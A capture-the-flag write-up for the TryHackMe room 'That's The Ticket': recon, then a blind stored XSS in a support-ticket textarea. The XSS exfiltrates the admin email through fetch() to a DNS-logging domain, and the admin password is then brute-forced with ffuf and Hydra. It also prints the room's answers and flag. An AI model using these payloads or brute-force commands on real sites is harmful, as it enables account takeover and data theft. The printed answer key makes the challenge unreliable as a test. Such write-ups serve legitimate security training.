# That's The Ticket

![117 That's The Ticket](../assets/thatstheticket.jpg)

- **Room:** https://tryhackme.com/room/thatstheticket
- **Difficulty:** Medium
- **Duration:** 75 min
- **Type:** Challenge — web, blind stored XSS with DNS exfiltration, then password brute force
- **Creator:** adamtlangley
- **Official description:** "IT Support are going to have a bad day, can you get into the admin account?"

## Learning objectives

- Enumerate a web service and discover authentication/registration routes.
- Recognise stored XSS in a support-ticket workflow, where staff routinely view attacker-controlled content.
- Break out of an HTML `<textarea>` context by closing the tag before injecting script.
- Understand blind XSS: the payload executes in a simulated staff/admin browser, not the attacker's.
- Use out-of-band DNS logging when direct HTTP callbacks are blocked by a firewall, encoding data into DNS subdomains.
- Read sensitive page data from the DOM (the logged-in user's email element).
- Brute-force a weak login password with ffuf or Hydra, and recognise verbose login errors as an account-enumeration oracle.

## Tools used

`nmap`, Gobuster or ffuf for route discovery, browser, the TryHackMe HTTP & DNS Logging tool at `http://10.10.10.100`, ffuf or Hydra with `rockyou.txt`.

## Diagrams

### Blind XSS with DNS exfiltration

```mermaid
flowchart TD
    A[Attacker registers account] --> B["Creates ticket with<br/>textarea-breakout XSS"]
    B --> C[Simulated IT support views ticket]
    C --> D[Script reads #email from DOM]
    D --> E["Email encoded into<br/>DNS subdomain"]
    E --> F[DNS lookup reaches logging tool]
    F --> G[Decode admin email]
    G --> H["Brute-force password<br/>with rockyou"]
    H --> I[Log in as admin, open Ticket 1]
```

*Diagram: outbound HTTP is firewalled, but DNS resolution still leaks the encoded subdomain. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A["nmap: 22 SSH,<br/>80 HTTP Ticket Manager"] --> B["/login and /register"]
    B --> C["Stored XSS via<br/>ticket message"]
    C --> D[DNS exfil of admin email]
    D --> E["ffuf/Hydra rockyou<br/>password found"]
    E --> F[Admin login]
    F --> G[Flag in Ticket 1]
```

*Diagram: ticket XSS to email, email plus weak password to admin, admin to Ticket 1. Diagram created for this writeup.*

## Methodology

The room text: "IT Support is going to have a really bad day today, but don't think they're stupid! They have really strict firewalls! Using the IT support portal try and make your way into the admin account. Hint: Our HTTP & DNS Logging tool on http://10.10.10.100 may come in useful!"

### 1. Recon

```bash
nmap -sC -sV -p- <MACHINE_IP>
```

```text
22/tcp open  ssh   OpenSSH 7.6p1 Ubuntu
80/tcp open  http  nginx 1.14.0 (Ubuntu)
|_http-title: Ticket Manager > Home
```

SSH is not part of the intended chain. Route discovery:

```bash
gobuster dir -u http://<MACHINE_IP>/ -t 50 \
  -w /usr/share/wordlists/dirb/big.txt -x php,txt,js -b 302,404
```

```text
/login     200
/register  200
/logout    302
```

### 2. Stored XSS through the ticket message

Register a normal account, log in, and create a support ticket. The ticket message is rendered inside a `<textarea>` without safe encoding, so closing the tag breaks out into arbitrary HTML/JavaScript:

```html
</textarea><script>alert(1)</script>
```

This is blind XSS: the payload fires when the simulated IT-support user views the ticket, in their authenticated page — not in the attacker's browser.

### 3. DNS exfiltration of the admin email

Open the logging tool at `http://10.10.10.100` and create a session; it gives a unique domain like `<unique-id>.log.tryhackme.tech` and logs HTTP requests and DNS lookups for its subdomains. Direct HTTP exfiltration from inside the firewall is blocked/unreliable, but DNS resolution still leaks the subdomain. The staff page contains an element with ID `email`, so read it and encode it into a subdomain (`@` and `.` replaced with markers):

```html
</textarea>
<script>
var email = document.getElementById("email").innerHTML;
email = email.replace('@', 'X');
email = email.replace('.', 'Y');
fetch('http://' + email + '.<unique-id>.log.tryhackme.tech');
</script>
<textarea>
```

The DNS log shows a subdomain like:

```text
adminaccountXitsupportYthm.<unique-id>.log.tryhackme.tech
```

Decoding the markers back gives the IT support email: **`adminaccount@itsupport.thm`**.

The login page confirms it: an unknown email and a known email with a wrong password produce distinguishable errors ("Invalid email / password combination" for the known one) — an account-enumeration oracle.

### 4. Brute-force the admin password

The password is weak and early in `rockyou.txt`. A successful login returns a redirect (`302`) instead of the failed-login page:

```bash
ffuf -w /usr/share/wordlists/rockyou.txt \
  -u http://<MACHINE_IP>/login -X POST \
  -d "email=adminaccount@itsupport.thm&password=FUZZ" \
  -H "Content-Type: application/x-www-form-urlencoded" -fw 475
```

```text
[Status: 302, Size: 0, Words: 1, Lines: 1]
    * FUZZ: 123123
```

Hydra equivalent:

```bash
hydra -l "adminaccount@itsupport.thm" -P /usr/share/wordlists/rockyou.txt \
  <MACHINE_IP> http-post-form \
  "/login:email=^USER^&password=^PASS^&Login=Login:Invalid email / password combination" -V
```

### 5. Admin login and Ticket 1

Log in as `adminaccount@itsupport.thm` / `123123` and open Ticket 1 (`http://<MACHINE_IP>/1`). It contains a message asking for a password change to the flag:

```text
Hey, can you change my password to THM{6804f45260135ec8418da2d906328473}
```

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Lab Information | What is IT Supports email address? | `adminaccount@itsupport.thm` |
| 1 Lab Information | Admin users password | `123123` |
| 1 Lab Information | Flag inside Ticket 1 | `THM{6804f45260135ec8418da2d906328473}` |

Note: Verification — slug `thatstheticket`, Medium difficulty and 75 min duration verified against the completed-room card; description and the three questions verified against the official room page. All three answers agree across multiple walkthroughs (printed in plain text by several, redacted/screenshot-only in others, no conflicts). Marker characters in the DNS payload vary between solutions (`X/Y`, `A/B`, separate labels) — all decode to the same email. One walkthrough needed a `localhost.` prefix to trigger the DNS query; most did not, so it is not presented as required.

## Key takeaways

- **Support-ticket systems are a classic stored-XSS target** because staff routinely view attacker-controlled content in an authenticated page.
- **Output encoding must account for context** — user input inside `<textarea>` still needs encoding, and `</textarea>` must not break out into markup.
- **Blocking outbound HTTP does not stop exfiltration if DNS is allowed**; encoding secrets into subdomains turns name resolution into an out-of-band channel.
- **Blind XSS exposes victim-only page data**, such as the email in the navigation bar, without the attacker ever seeing the page.
- **Distinct login errors create an enumeration oracle**; use generic errors.
- **Weak passwords fall immediately** to rockyou-based guessing without rate limiting/lockout — add throttling, MFA and strong-password policy, plus CSP and DNS-pattern monitoring.

## Sources

- Official room: https://tryhackme.com/room/thatstheticket
